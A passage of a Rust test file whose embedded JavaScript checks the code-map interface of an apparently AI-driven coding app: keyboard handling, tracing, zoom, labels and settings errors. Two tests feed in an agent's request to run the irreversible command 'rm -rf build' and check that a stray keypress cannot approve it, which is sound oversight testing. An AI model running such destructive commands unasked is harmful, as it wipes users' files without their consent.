    assert_eq!(result["third"], serde_json::json!(["2", 2]));
    assert_eq!(result["again"], serde_json::json!(["", 5, 3]));
}

#[test]
fn keys_pressed_under_the_large_map_go_to_what_stands_over_it_and_to_no_other_tab() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const large = document.getElementById("map-large");
        const prefs = document.getElementById("prefs");
        const settled = async () => {
          for (let n = 0; n < 4; n++) await tick();
        };
        // a second tab, so there is one to go to
        document.getElementById("fresh").click();
        await tick();
        await begin("Clean the build");
        await openLarge();
        await pickPeak("src/tools.rs", "map-large-chart");
        // Ctrl+Tab goes nowhere under the map: the map is of the tab on screen
        press(document, "Tab", { ctrlKey: true });
        await settled();
        const tab = [document.querySelector("#tab-list .tab.on").dataset.tab, large.hidden];
        // settings opened over the map close first, and the map keeps its file
        // Ctrl on Windows and Linux, the command key on a Mac
        press(document, ",", { ctrlKey: true, metaKey: true });
        await settled();
        const over = !prefs.hidden;
        press(document, "Escape");
        await settled();
        const closed = [prefs.hidden, large.hidden, factsOf("map-large-facts").file];
        // a question comes while the map is open. a number pressed on the map is not an answer
        emit("ibexx-ask", { tab: 1, id: 1, effect: "irreversible", tool: "shell", detail: "rm -rf build", forever: null });
        await settle();
        peak("src/tools.rs", "map-large-chart").focus();
        press(document.activeElement, "1");
        await settled();
        const under = made("answer");
        // with the map closed the same key answers
        press(document, "Escape");
        press(document, "Escape");
        await settled();
        press(document.body, "1");
        await settled();
        return { tab, over, closed, under, open: [large.hidden, made("answer").length] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(result["tab"], serde_json::json!(["1", false]));
    assert_eq!(result["over"], true);
    // Esc closed the settings, not the map under them, and the file stayed picked
    assert_eq!(
        result["closed"],
        serde_json::json!([true, false, "src/tools.rs"])
    );
    assert_eq!(result["under"], serde_json::json!([]));
    assert_eq!(result["open"], serde_json::json!([true, 1]));
}

#[test]
fn a_number_pressed_on_the_large_map_does_not_answer_the_question_under_it() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const large = document.getElementById("map-large");
        await begin("Clean the build");
        await openLarge();
        emit("ibexx-ask", { id: 1, effect: "irreversible", tool: "shell", detail: "rm -rf build", forever: null });
        await settle();
        peak("src/tools.rs", "map-large-chart").focus();
        press(document.activeElement, "1");
        for (let n = 0; n < 4; n++) await tick();
        return { under: made("answer"), large: large.hidden };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    // it allowed `rm -rf build`, a question the map was hiding
    assert_eq!(result["under"], serde_json::json!([]));
    assert_eq!(result["large"], false);
}

#[test]
fn the_box_over_the_large_map_ends_a_trace_only_with_enter() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const find = document.getElementById("map-find");
        const facts = () => factsOf("map-large-facts");
        const type = async (words) => {
          find.value = words;
          find.dispatchEvent(new Event("input"));
          for (let n = 0; n < 4; n++) await tick();
        };
        const pause = () => new Promise((done) => setTimeout(done, 320));
        await pickPeak("tests/agent.rs", "map-large-chart");
        await act("Trace");
        // a letter typed while the trace waits for its end shows a file and ends nothing
        await type("t");
        const letter = [facts().said, chart.querySelector(".peak.on")?.dataset.path || "", made("code_map_trace").length];
        await type("tools");
        await pause();
        const paused = [facts().said, made("code_map_trace").length];
        press(find, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        return { letter, paused, entered: [facts().file, facts().heads, made("code_map_trace")] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    let waiting = serde_json::json!(["Rust · rank 4 of 5", "Pick the file to trace to"]);
    // the first letter ended the trace at the first file it fitted
    assert_eq!(
        result["letter"],
        serde_json::json!([waiting, "src/tools.rs", 0])
    );
    assert_eq!(result["paused"], serde_json::json!([waiting, 0]));
    assert_eq!(
        result["entered"],
        serde_json::json!([
            "tests/agent.rs",
            ["To tools.rs"],
            [{"workspace": "C:/work", "from": "tests/agent.rs", "to": "src/tools.rs"}]
        ])
    );
}

#[test]
fn the_map_counts_as_the_engine_counts_and_takes_its_spelling_of_a_file() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const settled = async () => {
          for (let n = 0; n < 4; n++) await tick();
        };
        // the agent names a file in other capitals than the map spells it with, as it may on Windows
        const told = replies.code_map_file;
        replies.code_map_file = (asked) => told({ ...asked, path: asked.path.toLowerCase() });
        await openMap();
        await begin("Read the agent");
        emit("ibexx-event", { tab: 0, type: "model_response", text: null, tool_calls: [{ id: "c1", name: "read_file", args: { path: "SRC/Agent.rs" } }], usage: { input_tokens: 10, output_tokens: 1, cache_read_tokens: 0, cache_write_tokens: 0 } });
        await settled();
        const row = document.querySelector("#map-facts .map-row");
        const where = [factsOf().heads[0], row.dataset.path];
        row.click();
        await settled();
        const capitals = [factsOf().file, factsOf().heads[0], peak("src/agent.rs").classList.contains("on")];
        // the engine names sixty files of a ring and forty definitions at most, and says how many there are
        replies.code_map_file = (asked) => ({ ...told(asked), defines_count: 57 });
        let answer;
        replies.code_map_impact = () => new Promise((done) => (answer = () => done({ rings: [["src/agent.rs", "src/main.rs"]], counts: [75], all: 90 })));
        await openLarge();
        await pickPeak("src/tools.rs", "map-large-chart");
        const facts = () => factsOf("map-large-facts");
        const more = () => [...document.querySelectorAll("#map-large-facts .more")].map((line) => line.textContent);
        const defines = [facts().heads.at(-1), more()];
        await act("Reach");
        const asking = facts().heads;
        answer();
        await settled();
        return { where, capitals, defines, asking, reached: [facts().heads, more()] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(
        result["where"],
        serde_json::json!(["The agent is in", "SRC/Agent.rs"])
    );
    // the file is the map's, whatever capitals the agent wrote it in: its facts are shown
    assert_eq!(
        result["capitals"],
        serde_json::json!(["src/agent.rs", "Used by2", true])
    );
    // two definitions named of fifty-seven
    assert_eq!(
        result["defines"],
        serde_json::json!(["Defines57", ["and 33 more"]])
    );
    // no number before the engine has given one
    assert_eq!(
        result["asking"],
        serde_json::json!(["A change here reaches"])
    );
    assert_eq!(
        result["reached"],
        serde_json::json!([
            ["A change here reaches90", "The files that use it75"],
            ["and 63 more"]
        ])
    );
}

#[test]
fn the_map_is_used_with_the_keyboard_without_a_tab_stop_for_every_file() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const settled = async () => {
          for (let n = 0; n < 4; n++) await tick();
        };
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const box = document.getElementById("map-large-facts");
        // the peaks are no Tab stops: the box over the map and the lists beside it are
        const stops = chart.querySelectorAll('.peak[tabindex="0"]').length;
        const role = chart.getAttribute("role");
        const pressedPeaks = () => [...chart.querySelectorAll('.peak[aria-pressed="true"]')].map((one) => one.dataset.path);
        const none = pressedPeaks();
        // a row pressed with the keyboard: the keyboard is then on the first thing to do with the file
        const row = [...box.querySelectorAll("button.map-row")].find((one) => one.dataset.path === "src/tools.rs");
        row.focus();
        row.click();
        await settled();
        const afterRow = [document.activeElement.tagName, document.activeElement.className, document.activeElement.tagName === "BODY" ? "" : document.activeElement.textContent, pressedPeaks()];
        // a button pressed stays the one the keyboard is on, though the list was written anew
        const reach = [...box.querySelectorAll(".map-act")].find((button) => button.textContent === "Reach");
        reach.focus();
        reach.click();
        await settled();
        const afterReach = [document.activeElement.tagName === "BODY" ? "" : document.activeElement.textContent, document.activeElement.getAttribute("aria-pressed"), box.contains(document.activeElement)];
        // and a list written anew while the keyboard is elsewhere does not take it
        document.getElementById("map-find").focus();
        press(document, "Escape");
        await settled();
        return { stops, role, none, afterRow, afterReach, elsewhere: document.activeElement.id };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(result["stops"], 0);
    assert_eq!(result["role"], "group");
    assert_eq!(result["none"], serde_json::json!([]));
    assert_eq!(
        result["afterRow"],
        serde_json::json!(["BUTTON", "map-act", "Add to chat", ["src/tools.rs"]])
    );
    assert_eq!(
        result["afterReach"],
        serde_json::json!(["Reach", "true", true])
    );
    assert_eq!(result["elsewhere"], "map-find");
}

#[test]
fn a_drag_writes_no_name_anew_and_the_same_files_are_not_set_out_again() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await begin("Look around");
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const box = chart.getBoundingClientRect();
        const at = { clientX: box.left + box.width / 2, clientY: box.top + box.height / 2, bubbles: true, cancelable: true };
        const name = () => chart.querySelector("text:not(.range)");
        // a drag moves the ground and writes nothing anew
        const first = name();
        const scene = chart.firstElementChild.getAttribute("transform");
        chart.dispatchEvent(new WheelEvent("wheel", { ...at, deltaY: -400 }));
        const zoomed = name();
        chart.dispatchEvent(new PointerEvent("pointerdown", { ...at, button: 0, pointerId: 7 }));
        chart.dispatchEvent(new PointerEvent("pointermove", { ...at, clientX: at.clientX - 60, clientY: at.clientY - 30, pointerId: 7 }));
        chart.dispatchEvent(new PointerEvent("pointerup", { ...at, clientX: at.clientX - 60, clientY: at.clientY - 30, pointerId: 7 }));
        const dragged = [zoomed.isConnected, chart.firstElementChild.getAttribute("transform") !== scene];
        // the same files joined the same way are not set out again when the map is made again
        const stood = ground.at;
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null, unread: null });
        for (let n = 0; n < 8; n++) await tick();
        const kept = [ground.at === stood, made("code_map").length];
        // a file more, and the ground is set out for it
        replies.code_map = { ...replies.code_map, nodes: [...replies.code_map.nodes, { path: "src/new.rs", rank: 0.01, used_by: 0, uses: 0, defs: 1, recent: true, lang: "Rust", names: [] }], files: 6 };
        await begin("Add a file");
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null, unread: null });
        for (let n = 0; n < 8; n++) await tick();
        return { named: !!first, dragged, kept, moved: [ground.at !== stood, ground.at.length] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(result["named"], true);
    assert_eq!(result["dragged"], serde_json::json!([true, true]));
    assert_eq!(result["kept"], serde_json::json!([true, 2]));
    assert_eq!(result["moved"], serde_json::json!([true, 6]));
}

#[test]
fn a_long_name_leaves_room_for_what_stands_beside_it() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        // a long name in a deep folder, and a definition with a long name
        const long = "src/network/transport/connection_manager.rs";
        replies.code_map = { ...replies.code_map, nodes: replies.code_map.nodes.map((node, at) => (at === 0 ? { ...node, path: long, used_by: 137 } : node)) };
        const told = replies.code_map_file;
        replies.code_map_file = (asked) => ({ ...told({ ...asked, path: "src/agent.rs" }), path: asked.path, defines: [{ name: "a_definition_with_a_name_that_goes_on_for_sixty_seven_characters_in_all", kind: "function", line: 3 }] });
        await openMap();
        const row = document.querySelector(`#map-facts .map-row[data-path="${long}"]`);
        const beside = row.querySelector(".with");
        const most = [beside.textContent, beside.getBoundingClientRect().width > 30, beside.scrollWidth <= beside.clientWidth, row.querySelector(".path").getBoundingClientRect().width > 30];
        await pickPeak(long);
        const panel = document.getElementById("panel");
        const chip = document.querySelector("#map-facts .def");
        return { most, chip: [chip.title.startsWith("a_definition_with"), chip.getBoundingClientRect().right <= document.getElementById("map-facts").getBoundingClientRect().right + 1], sideways: panel.scrollWidth > panel.clientWidth };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    // the count beside a long name in a deep folder was squeezed to nothing
    assert_eq!(
        result["most"],
        serde_json::json!(["137 use it", true, true, true])
    );
    assert_eq!(result["chip"], serde_json::json!([true, true]));
    assert_eq!(result["sideways"], false);
}

#[test]
fn the_large_map_keeps_its_place_under_the_pointer_after_the_window_changed_size() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const card = document.querySelector(".map-card");
        const scene = chart.firstElementChild;
        // the window is made lower under the open map: the sheet no longer fills its box
        card.style.height = Math.round(card.getBoundingClientRect().height * 0.85) + "px";
        const box = chart.getBoundingClientRect();
        // away from the middle, where the old sum happened to be right
        const [x, y] = [box.left + box.width * 0.2, box.top + box.height * 0.3];
        // the place on the ground that is under the pointer stays under it while the look comes closer
        const under = new DOMPoint(x, y).matrixTransform(scene.getScreenCTM().inverse());
        chart.dispatchEvent(new WheelEvent("wheel", { clientX: x, clientY: y, deltaY: -500, bubbles: true, cancelable: true }));
        const now = under.matrixTransform(scene.getScreenCTM());
        const drift = Math.hypot(now.x - x, now.y - y);
        // and the map is drawn again for the room it now has
        const before = chart.getAttribute("viewBox");
        window.dispatchEvent(new Event("resize"));
        await new Promise((done) => setTimeout(done, 300));
        const room = chart.getBoundingClientRect();
        return { closer: scene.getAttribute("transform").includes("scale(1.0000)") === false, held: drift < 1.5, drift: Math.round(drift * 10) / 10, sized: [before !== chart.getAttribute("viewBox"), chart.getAttribute("viewBox") === `0 0 ${Math.round(room.width)} ${Math.round(room.height)}`] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(result["closer"], true);
    assert_eq!(result["held"], true, "{result}");
    assert_eq!(result["sized"], serde_json::json!([true, true]));
}

#[test]
fn the_large_map_does_not_stay_open_over_another_folder_or_a_map_that_failed() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const large = document.getElementById("map-large");
        const first = replies.code_map;
        const other = { ...first, nodes: [{ path: "lib/only.py", rank: 1, used_by: 0, uses: 0, defs: 3, recent: false, lang: "Python", names: [] }], edges: [], files: 1 };
        replies.code_map = (asked) => (asked.workspace === "C:/work" ? first : other);
        const settled = async () => {
          for (let n = 0; n < 8; n++) await tick();
        };
        const shown = () => [large.hidden, [...document.querySelectorAll("#map-chart .peak")].map((one) => one.dataset.path).sort()];
        // the large map is of the folder on screen: another folder is opened under it
        await openLarge();
        await pickPeak("src/tools.rs", "map-large-chart");
        document.querySelector('#map-show [data-show="touched"]').click();
        await useFolder("C:/other");
        await settled();
        const moved = shown();
        // opened again it is the new folder's, with every file standing out
        document.getElementById("map-grow").click();
        await settled();
        const again = [large.hidden, [...document.querySelectorAll("#map-large-chart .peak")].map((one) => one.dataset.path), document.querySelector('#map-show [aria-checked="true"]').dataset.show, factsOf("map-large-facts").file];
        // a map that fails to come again takes the large view with it
        await begin("Change something");
        replies.code_map = () => { throw "the folder was not found"; };
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null, unread: null });
        await settled();
        return { moved, again, broke: [large.hidden, document.getElementById("map-none").textContent] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    // it stayed open with the folder that was left drawn in it
    assert_eq!(result["moved"], serde_json::json!([true, ["lib/only.py"]]));
    assert_eq!(
        result["again"],
        serde_json::json!([false, ["lib/only.py"], "all", ""])
    );
    assert_eq!(
        result["broke"],
        serde_json::json!([true, "the folder was not found"])
    );
}

#[test]
fn what_the_pointer_ringed_goes_with_it_and_a_peak_stands_where_it_is_ringed() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const settled = async () => {
          for (let n = 0; n < 4; n++) await tick();
        };
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const box = document.getElementById("map-large-facts");
        const over = (path) => peak(path, "map-large-chart").dispatchEvent(new MouseEvent("mouseenter"));
        const off = (path) => peak(path, "map-large-chart").dispatchEvent(new MouseEvent("mouseleave"));
        const names = () => [...chart.querySelectorAll("text:not(.range)")].map((text) => text.textContent).sort();
        const key = () => ["map-key", "map-key-links", "map-key-trace", "map-key-reach"].filter((id) => getComputedStyle(document.getElementById(id)).display !== "none");
        const fill = (path) => getComputedStyle(peak(path, "map-large-chart").querySelector(".face")).fill;
        // where the agent was is coloured while the map is at rest, and gives the colour up to a file's links
        camp.lit.add("docs/gen.py");
        lightMaps();
        const peach = fill("docs/gen.py");
        const lit = [peach !== fill("src/main.rs")];
        await pickPeak("src/tools.rs", "map-large-chart");
        lit.push(fill("docs/gen.py") === peach);
        // the pointer is on another file when the picked one is let go: its ring goes with it
        over("docs/gen.py");
        const ringed = chart.querySelectorAll(".ring").length;
        press(document, "Escape");
        await settled();
        off("docs/gen.py");
        const left = chart.querySelectorAll(".ring").length;
        // a file pointed at and then picked is named once
        await pickPeak("src/tools.rs", "map-large-chart");
        over("docs/gen.py");
        await pickPeak("docs/gen.py", "map-large-chart");
        const once = names().filter((name) => name === "gen.py").length;
        // two files of one name are told apart by their folders
        await pickPeak("src/agent.rs", "map-large-chart");
        const apart = names();
        // a trace is the bright line, and the key says so
        await pickPeak("tests/agent.rs", "map-large-chart");
        await act("Trace");
        await pickPeak("src/tools.rs", "map-large-chart");
        const way = [getComputedStyle(chart.querySelector(".trail.way")).stroke === getComputedStyle(document.documentElement).getPropertyValue("--bright").trim() || getComputedStyle(chart.querySelector(".trail.way")).stroke, key()];
        press(document, "Escape");
        press(document, "Escape");
        await settled();
        // looked at six times closer, a peak still stands where its ring is drawn
        const room = chart.getBoundingClientRect();
        for (let n = 0; n < 6; n++) chart.dispatchEvent(new WheelEvent("wheel", { clientX: room.left + room.width / 2, clientY: room.top + room.height / 2, deltaY: -400, bubbles: true, cancelable: true }));
        await pickPeak("src/tools.rs", "map-large-chart");
        over("src/agent.rs");
        const ring = chart.querySelector(".ring").getBoundingClientRect();
        const face = peak("src/agent.rs", "map-large-chart").querySelector(".face").getBoundingClientRect();
        const apartBy = Math.abs(ring.top + ring.height / 2 - (face.top + face.height / 2));
        off("src/agent.rs");
        // a page that hides the first things to do with a file: the keyboard lands on one that is seen
        const hide = document.createElement("style");
        hide.textContent = "#map-large-facts .map-act:nth-child(-n+2) { display: none; }";
        document.head.append(hide);
        const row = [...box.querySelectorAll("button.map-row")].find((one) => one.dataset.path === "src/agent.rs");
        row.focus();
        row.click();
        await settled();
        return { lit, rings: [ringed, left], once, apart, way: [way[0] === true || /253, 253, 254/.test(String(way[0])), way[1]], near: [getComputedStyle(chart).getPropertyValue("--near") > 5, apartBy < 6], focus: document.activeElement.textContent };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(result["lit"], serde_json::json!([true, false]));
    // the ring was left on the map when the picked file was let go under the pointer
    assert_eq!(result["rings"], serde_json::json!([1, 0]));
    // it was written by the pointer and again by the map, five pixels apart
    assert_eq!(result["once"], 1);
    assert_eq!(
        result["apart"],
        serde_json::json!(["main.rs", "src/agent.rs", "tools.rs"])
    );
    assert_eq!(result["way"], serde_json::json!([true, ["map-key-trace"]]));
    // six times closer the peak was drawn up to thirty pixels under its ring and its lines
    assert_eq!(result["near"], serde_json::json!([true, true]));
    assert_eq!(result["focus"], "Trace");
}

#[test]
fn the_side_panels_map_marks_every_file_and_raises_the_one_picked() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        // a hundred files: in the side panel the fifty-two lowest ranked are dots, and one of them
        // picked stands up as a peak with its name
        const nodes = Array.from({ length: 100 }, (_, i) => ({ path: `dir${i % 25}/file${i}.rs`, lang: "Rust", rank: 1 / (i + 1), used_by: 100 - i, uses: 1, defs: 3, recent: false, names: [] }));
        replies.code_map = { files: 100, cut: 0, left_out: 0, limit: 20000, nodes, edges: [[95, 0, 1]] };
        replies.code_map_file = ({ path }) => ({ path, lang: "Rust", place: 96, files: 100, recent: false, defines: [], uses: [], used_by: [], uses_count: 1, used_by_count: 0, reach: 0, changes_with: [] });
        await openMap();
        const chart = document.getElementById("map-chart");
        const shown = (path) => getComputedStyle(peak(path).querySelector(".face")).display !== "none";
        const rest = [chart.querySelectorAll(".peak").length, chart.querySelectorAll(".peak.minor").length, shown("dir20/file95.rs")];
        await pickPeak("dir20/file95.rs");
        const names = [...chart.querySelectorAll("text")].map((text) => text.textContent);
        return { rest, picked: [shown("dir20/file95.rs"), peak("dir20/file95.rs").classList.contains("on"), names.includes("file95.rs"), chart.querySelectorAll(".trail.out").length] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    // a file past the forty-eighth had no mark there, and its links lit with no file to start from
    assert_eq!(result["rest"], serde_json::json!([100, 52, false]));
    assert_eq!(result["picked"], serde_json::json!([true, true, true, 1]));
}

#[test]
fn a_picked_files_links_are_told_apart_by_the_way_they_go_and_named_alone() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const settled = async () => {
          for (let n = 0; n < 4; n++) await tick();
        };
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const box = document.getElementById("map-large-facts");
        const names = () => [...chart.querySelectorAll("text:not(.range)")].map((text) => text.textContent).sort();
        const key = () => ["map-key", "map-key-links", "map-key-reach"].filter((id) => getComputedStyle(document.getElementById(id)).display !== "none");
        const lines = () => [chart.querySelectorAll(".trail.in").length, chart.querySelectorAll(".trail.out").length, chart.querySelectorAll(".trail.guess").length];
        const rest = [names().length, key(), chart.classList.contains("showing")];
        await pickPeak("src/agent.rs", "map-large-chart");
        // two files use it and it uses one: the links are told apart by the way they go, on the
        // map and in the lists, and the names on the map are its own and its links' alone
        const picked = { lines: lines(), names: names(), key: key(), stepsBack: chart.classList.contains("showing"), heads: [...box.querySelectorAll("h3")].map((head) => head.className) };
        // the pointer on a row of a list rings that file on the map, and the links stay as they are
        const row = [...box.querySelectorAll("button.map-row")].find((one) => one.dataset.path === "src/tools.rs");
        row.dispatchEvent(new MouseEvent("mouseenter"));
        const pointed = [chart.querySelectorAll(".ring").length, row.classList.contains("point"), lines()];
        row.dispatchEvent(new MouseEvent("mouseleave"));
        // and the pointer on a peak marks its row, without the links becoming that file's
        peak("src/main.rs", "map-large-chart").dispatchEvent(new MouseEvent("mouseenter"));
        const over = [[...box.querySelectorAll(".map-row.point")].map((one) => one.dataset.path), lines(), chart.querySelector(".peak.on").dataset.path];
        peak("src/main.rs", "map-large-chart").dispatchEvent(new MouseEvent("mouseleave"));
        const left = [chart.querySelectorAll(".ring").length, box.querySelectorAll(".map-row.point").length];
        // a reach is told by colour alone
        await pickPeak("src/tools.rs", "map-large-chart");
        await act("Reach");
        return { rest, picked, pointed, over, left, reach: [chart.querySelectorAll(".trail").length, chart.querySelectorAll(".peak.step1").length, key()] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    // at rest the best ranked are named and the key says what the marks are
    assert_eq!(result["rest"], serde_json::json!([4, ["map-key"], false]));
    let picked = &result["picked"];
    // two in, one out, and the one that is only inferred from a name is broken
    assert_eq!(picked["lines"], serde_json::json!([2, 1, 1]));
    assert_eq!(
        picked["names"],
        serde_json::json!(["main.rs", "src/agent.rs", "tools.rs"])
    );
    assert_eq!(picked["key"], serde_json::json!(["map-key-links"]));
    assert_eq!(picked["stepsBack"], true);
    // the lists of links are headed in the colours the links have on the map
    assert_eq!(picked["heads"], serde_json::json!(["in", "out", "", ""]));
    assert_eq!(result["pointed"], serde_json::json!([1, true, [2, 1, 1]]));
    assert_eq!(
        result["over"],
        serde_json::json!([["src/main.rs"], [2, 1, 1], "src/agent.rs"])
    );
    assert_eq!(result["left"], serde_json::json!([0, 0]));
    // no line to each of the files a change reaches
    assert_eq!(
        result["reach"],
        serde_json::json!([0, 2, ["map-key-reach"]])
    );
}

#[test]
fn the_lesser_files_are_dots_on_the_whole_map_and_rise_with_a_link_or_a_closer_look() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        // a hundred files, each in a folder of four: the thirty lowest ranked are past the seventy
        // that stand as peaks on the whole map
        const nodes = Array.from({ length: 100 }, (_, i) => ({ path: `dir${i % 25}/file${i}.rs`, lang: "Rust", rank: 1 / (i + 1), used_by: 100 - i, uses: 1, defs: 3, recent: false, names: [] }));
        replies.code_map = { files: 100, cut: 0, left_out: 0, limit: 20000, nodes, edges: [[95, 0, 1], [3, 0, 1]] };
        replies.code_map_file = ({ path }) => ({ path, lang: "Rust", place: 1, files: 100, recent: false, defines: [], uses: [], used_by: [], uses_count: 0, used_by_count: 0, reach: 0, changes_with: [] });
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const minor = () => chart.querySelectorAll(".peak.minor").length;
        const shown = (path) => getComputedStyle(peak(path, "map-large-chart").querySelector(".face")).display !== "none";
        const rest = [minor(), shown("dir0/file0.rs"), shown("dir20/file95.rs"), chart.querySelectorAll(".peak").length];
        // a lesser file that the picked one is joined to stands up as a peak
        await pickPeak("dir0/file0.rs", "map-large-chart");
        const linked = [shown("dir20/file95.rs"), shown("dir21/file96.rs")];
        press(document, "Escape");
        for (let n = 0; n < 4; n++) await tick();
        // and a closer look raises the rest
        const room = chart.getBoundingClientRect();
        chart.dispatchEvent(new WheelEvent("wheel", { clientX: room.left + room.width / 2, clientY: room.top + room.height / 2, deltaY: -400, bubbles: true, cancelable: true }));
        return { rest, linked, closer: [minor(), shown("dir21/file96.rs")] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    // three hundred peaks at once were a thicket: seventy stand, thirty of this hundred are dots
    assert_eq!(result["rest"], serde_json::json!([30, true, false, 100]));
    assert_eq!(result["linked"], serde_json::json!([true, false]));
    assert_eq!(result["closer"], serde_json::json!([0, true]));
}

#[test]
fn a_folder_with_nothing_to_map_says_so_and_a_map_that_fails_says_why() {
    let Some(result) = page(
        r##"
        replies.code_map = { files: 0, cut: 0, left_out: 0, limit: 20000, nodes: [], edges: [] };
        document.querySelector('#parts [data-part="map"]').click();
        for (let n = 0; n < 6; n++) await tick();
        const said = () => [document.getElementById("map-none").textContent, document.getElementById("map-none").hidden, document.getElementById("map-shown").hidden];
        const empty = said();
        replies.code_map = () => { throw "the map's grammars are missing"; };
        document.querySelector('#parts [data-part="now"]').click();
        document.querySelector('#parts [data-part="map"]').click();
        for (let n = 0; n < 6; n++) await tick();
        return { empty, refused: said() };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["empty"],
        serde_json::json!(["No source files here that the map reads", false, true])
    );
    assert_eq!(
        result["refused"],
        serde_json::json!(["the map's grammars are missing", false, true])
    );
}

#[test]
fn basecamps_parts_stand_evenly_across_its_row() {
    // with every part shown the row is full either way: two are hidden, as a person may keep it
    let Some(result) = page_after(
        r#"localStorage.setItem("basecamp", JSON.stringify({ order: [], hidden: ["dashboard", "map"] }));"#,
        r##"
        const row = document.getElementById("parts").getBoundingClientRect();
        const parts = [...document.querySelectorAll("#parts .part[data-part]")].filter((part) => !part.hidden).map((part) => part.getBoundingClientRect());
        const gaps = parts.slice(1).map((part, at) => Math.round(part.left - parts[at].right));
        return { count: parts.length, wide: Math.round(parts[0].width), left: Math.round(parts[0].left - row.left), right: Math.round(row.right - parts.at(-1).right), gaps };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["count"], 5);
    assert!(result["wide"].as_i64().unwrap() > 0, "{result}");
    // as much room after the last part as before the first: they were all pushed to one side,
    // with the room that was left over at the other
    let (left, right) = (
        result["left"].as_i64().unwrap(),
        result["right"].as_i64().unwrap(),
    );
    assert!((left - right).abs() <= 1, "{result}");
    let gaps: Vec<i64> = result["gaps"]
        .as_array()
        .unwrap()
        .iter()
        .map(|gap| gap.as_i64().unwrap())
        .collect();
    assert!(
        gaps.iter().max().unwrap() - gaps.iter().min().unwrap() <= 1,
        "{result}"
    );
    // and the room between them is the row's spare room, shared out
    assert!(gaps[0] > 10, "{result}");
}

#[test]
fn a_settings_file_that_does_not_read_is_said_and_no_switch_is_shown_as_on() {
    let Some(result) = page(
        r##"
        replies.prefs = () => { throw "settings.json is not valid settings: expected value at line 1"; };
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        return {
          open: !document.getElementById("prefs").hidden,
          switches: document.querySelectorAll("#prefs-switches .switch").length,
          on: document.querySelectorAll('#prefs-switches .switch[aria-checked="true"]').length,
          said: document.getElementById("prefs-said").textContent,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["open"], true);
    assert_eq!(result["switches"], 7);
    assert_eq!(result["on"], 0);
    assert!(
        result["said"]
            .as_str()
            .unwrap()
            .contains("not valid settings"),
        "{result}"
    );
}

#[test]
fn alt_and_a_number_shows_that_part_of_basecamp_and_ctrl_d_the_file_changed_last() {
    let Some(result) = page(
        r##"
        replies.file_diff = (asked) => ({ state: "changed", binary: false, hunks: [], added: 1, removed: 0 });
        const part = () => document.querySelector("#parts .part.on").dataset.part;
        const first = part();
        press(document, "3", { altKey: true });
        await tick();
        const third = part();
        press(document, "1", { altKey: true });
        await tick();
        const back = part();
        // a number past the last part does nothing
        press(document, "9", { altKey: true });
        await tick();
        const still = part();
        // no file changed yet: nothing to show
        press(document, "d", { ctrlKey: true, metaKey: true });
        await tick();
        const none = document.getElementById("diff").hidden;
        all.saves = [{ id: "s1" }];
        all.files.add("src/a.rs");
        all.files.add("src/b.rs");
        press(document, "d", { ctrlKey: true, metaKey: true });
        for (let n = 0; n < 4; n++) await tick();
        const last = document.getElementById("diff-path").textContent;
        press(document, "d", { ctrlKey: true, metaKey: true });
        for (let n = 0; n < 4; n++) await tick();
        const before = document.getElementById("diff-path").textContent;
        // typed into the message box, a plain d is a letter
        const box = document.getElementById("message");
        box.focus();
        press(box, "d");
        return { first, third, back, still, none, last, before, shown: !document.getElementById("diff").hidden, asked: made("file_diff").map((call) => call.path) };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["first"], "now");
    assert_eq!(result["third"], "choices");
    assert_eq!(result["back"], "now");
    assert_eq!(result["still"], "now");
    assert_eq!(result["none"], true);
    assert_eq!(result["last"], "src/b.rs");
    assert_eq!(result["before"], "src/a.rs");
    assert_eq!(result["shown"], true);
    assert_eq!(result["asked"], serde_json::json!(["src/b.rs", "src/a.rs"]));
}

#[test]
fn until_done_sends_the_checks_and_a_reviewer_with_one_message_and_draws_each_round() {
    let Some(result) = page(
        r##"
        const line = document.getElementById("until-line");
        const checks = document.getElementById("until-checks");
        const mode = () => document.getElementById("mode-name").textContent;
        const hiddenAtFirst = line.hidden;
        pickMode("Until done");
        const shown = !line.hidden;
        const typedAuto = checks.value;
        checks.value = "cargo test, npm run lint";
        // a plan changes nothing, so the two do not go together: one mode at a time
        pickMode("Plan");
        const offByPlan = line.hidden;
        pickMode("Until done");
        const planOff = mode();
        await begin("add the flag");
